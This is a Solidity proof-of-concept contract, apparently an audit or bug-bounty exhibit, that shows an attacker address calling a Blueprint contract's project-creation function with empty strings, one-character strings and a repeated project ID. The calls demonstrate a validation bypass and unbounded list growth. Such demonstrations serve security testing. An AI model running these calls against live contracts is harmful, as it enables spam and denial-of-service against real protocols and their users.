// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L03_r3 is ExhibitHarness {
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes4 sel = bytes4(keccak256("createProjectIDAndDeploymentRequest(bytes32,string,string)"));

        // 1. Empty strings should be accepted (validation bypass makes spam cheaper)
        bytes32 pid1 = keccak256("p1");
        bytes memory data1 = abi.encodeWithSelector(sel, pid1, "", "");
        bool ok1 = _bypass("emptyStringsAccepted", address(blueprint), data1);
        assertTrue(ok1, "empty strings rejected");

        // 2. Dust strings accepted (minimal calldata satisfying non-empty validation)
        bytes32 pid2 = keccak256("p2");
        vm.prank(ATTACKER);
        blueprint.createProjectIDAndDeploymentRequest(pid2, "a", "b");

        // 3. Repeated calls with same projectId should succeed (unbounded list growth)
        vm.startPrank(ATTACKER);
        blueprint.createProjectIDAndDeploymentRequest(pid2, "a", "b");
        vm.stopPrank();
    }
}
